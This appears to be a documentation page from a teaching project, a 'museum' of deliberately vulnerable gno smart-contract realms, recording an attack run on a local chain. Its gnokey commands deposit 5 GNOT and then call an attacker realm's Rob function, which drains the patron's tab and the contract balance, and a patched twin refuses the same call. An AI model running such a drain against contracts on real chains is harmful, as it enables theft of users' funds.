# Running the museum on a chain

The suite in `realms/e2e` proves the exploits in the VM. This page records the
same attack executed against a **running chain** with ordinary signed
transactions, so the demo is a chain transaction and not a test fixture.

## Start a local chain

```sh
export GNOROOT=/tmp/gno          # a gno checkout (v1.8.0)
cd cutpurse
gnodev local -add-account cutpurse=100000000000ugnot -deploy-key cutpurse -no-examples
```

`gnodev` serves RPC on `tcp://127.0.0.1:26657` and loads every package in the
workspace lazily at its canonical path, so `gno.land/r/<addr>/tavern` answers
immediately.

## Exhibit 1, on chain

Deposit 5 GNOT into the tavern through its own deposit path:

```sh
A=g1...                                   # the deployer address
B=gno.land/r/$A
gnokey maketx call -pkgpath $B/tavern -func Deposit -send 5000000ugnot \
  -gas-fee 1000000ugnot -gas-wanted 10000000 -chainid dev \
  -remote tcp://127.0.0.1:26657 cutpurse
```

Observed:

```
GAS USED:   2650853
HEIGHT:     3
STORAGE FEE:    59400ugnot
TOTAL TX COST:  1059400ugnot
EVENTS: [{"from":"g1lfn...","to":"g1hu8dz...","coins":[{"denom":"ugnot","amount":5000000}]}]
```

Before the attack:

```sh
gnokey query -remote tcp://127.0.0.1:26657 vm/qeval -data "$B/tavern.TabOf(\"$A\")"
# data: (5000000 int64)
gnokey query -remote tcp://127.0.0.1:26657 vm/qeval -data "$B/tavern.Till()"
# data: (5000000 int64)
```

The attack. One call, from an ordinary account, naming the patron and the
keeper:

```sh
gnokey maketx call -pkgpath $B/attacker -func Rob -args $A -args 5000000 \
  -gas-fee 1000000ugnot -gas-wanted 10000000 -chainid dev \
  -remote tcp://127.0.0.1:26657 cutpurse
```

Observed:

```
GAS USED:   2437735
HEIGHT:     5
TX HASH:    ahJ55ZoNF7SDE4nfiXU5QWnrh7ykDJRasDyji4mqvkA=
```

After the attack:

```sh
gnokey query -remote tcp://127.0.0.1:26657 vm/qeval -data "$B/tavern.TabOf(\"$A\")"
# data: (0 int64)
gnokey query -remote tcp://127.0.0.1:26657 vm/qeval -data "$B/tavern.Till()"
# data: (0 int64)
```

The patron's tab is gone and the tavern's balance is gone. The patched twin,
`tavernfix`, refuses the equivalent call.

## Shot list for the demo video

1. `gno test ./realms/e2e -v` — eight passes, two per exhibit.
2. `gnodev local ...` — the museum loads.
3. Deposit into the tavern, show `TabOf` and `Till` at 5 GNOT.
4. Call `attacker.Rob`, show both at zero.
5. Call `attacker.TryPatched` against `tavernfix` — the transaction fails.
6. `vm/qrender` on a sealed exhibit next to its vulnerable twin.

## Deploying to a public chain

```sh
ADDR=g1... ./scripts/deploy.sh
```

On a chain whose `code_submission_policy` is `inert` (Onyx is one), each package
is stored first and executed only after the chain's package approver enables
it. The script waits for that and reports anything still pending.
